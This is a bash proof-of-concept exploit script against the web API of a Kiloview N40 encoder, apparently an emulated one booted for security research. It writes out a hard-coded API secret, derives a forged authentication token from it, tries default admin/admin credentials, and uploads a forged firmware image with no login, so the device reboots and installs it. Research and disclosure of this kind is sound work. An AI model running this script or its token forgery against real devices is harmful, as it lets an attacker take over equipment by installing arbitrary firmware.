#!/bin/bash
# PoC against the web API of the emulated Kiloview N40 (boot it with e2e_boot.sh first).
# Prints every request and the real status line + JSON body of every response.
#
#  1. upload without any token                      -> refused ("Invalid token")
#  2. Klnk-Auth-Token = md5(serial + FIXED_HASH + nonce)  (api_utils.lua:9,53) -> session without login
#  3. factory default credentials admin / admin      -> session token
#  4. upload of the forged image with the Klnk token (NO credentials) -> accepted, device reboots
#
# usage: e2e_web_poc.sh <host:port> <serial> <forged.bin>
set -u
P=$1; SN=$2; F=$3
FIXED=vVYra34TX91jCT4Hknh1ttGuXvuDI25G
NONCE="b06-11-poc"
TOKEN=$(printf '%s%s%s' "$SN" "$FIXED" "$NONCE" | md5sum | cut -d' ' -f1)

req() {   # req <curl args...>  : print the request, then status line, Server header and body
    local T=$(mktemp) B=$(mktemp)
    curl -s -m 180 -D "$T" -o "$B" "$@"
    echo "   -> $(head -1 "$T" | tr -d '\r')  [$(grep -a '^Server:' "$T" | tr -d '\r')]"
    cat "$B"; echo
    rm -f "$T" "$B"
}

echo "# emulated Kiloview N40 at http://$P (QEMU host forward -> guest port 80); target file: $F"
echo "\$ curl http://$P/api/v1/firmware/get"
req "http://$P/api/v1/firmware/get"
echo "## 1. upload the forged image WITHOUT any token"
echo "\$ curl -X POST -F 'file=@$F;type=application/octet-stream' http://$P/api/v1/firmware/upgrade"
req -X POST -F "file=@$F;type=application/octet-stream" "http://$P/api/v1/firmware/upgrade"
echo "## 2. hard-coded API token: Klnk-Auth-Token = md5(device serial + '$FIXED' + Klnk-Auth-Nonce)"
echo "\$ printf '%s%s%s' '$SN' '$FIXED' '$NONCE' | md5sum"
echo "$TOKEN"
echo "\$ curl http://$P/api/v1/users/get            # no token (control)"
req "http://$P/api/v1/users/get"
echo "\$ curl -H 'Klnk-Auth-Nonce: $NONCE' -H 'Klnk-Auth-Token: $TOKEN' http://$P/api/v1/users/get"
req -H "Klnk-Auth-Nonce: $NONCE" -H "Klnk-Auth-Token: $TOKEN" "http://$P/api/v1/users/get"
echo "## 3. factory default credentials admin / admin"
echo "\$ curl -X POST -d 'user=admin&password=admin' http://$P/api/v1/users/login"
req -X POST -d "user=admin&password=admin" "http://$P/api/v1/users/login"
echo "## 4. upload the forged image with the hard-coded token (no credentials at all)"
echo "\$ curl -X POST -F 'file=@$F;type=application/octet-stream' -H 'Klnk-Auth-Nonce: $NONCE' -H 'Klnk-Auth-Token: $TOKEN' http://$P/api/v1/firmware/upgrade"
req -X POST -F "file=@$F;type=application/octet-stream" -H "Klnk-Auth-Nonce: $NONCE" -H "Klnk-Auth-Token: $TOKEN" \
    "http://$P/api/v1/firmware/upgrade"
echo "## result: accepted -> the device reboots itself (proxy.Reboot(2), api_firmware.lua:240); on the next boot the"
echo "## vendor initramfs runs process-firmware on the uploaded file (poc/e2e_update_boot_console.log)"
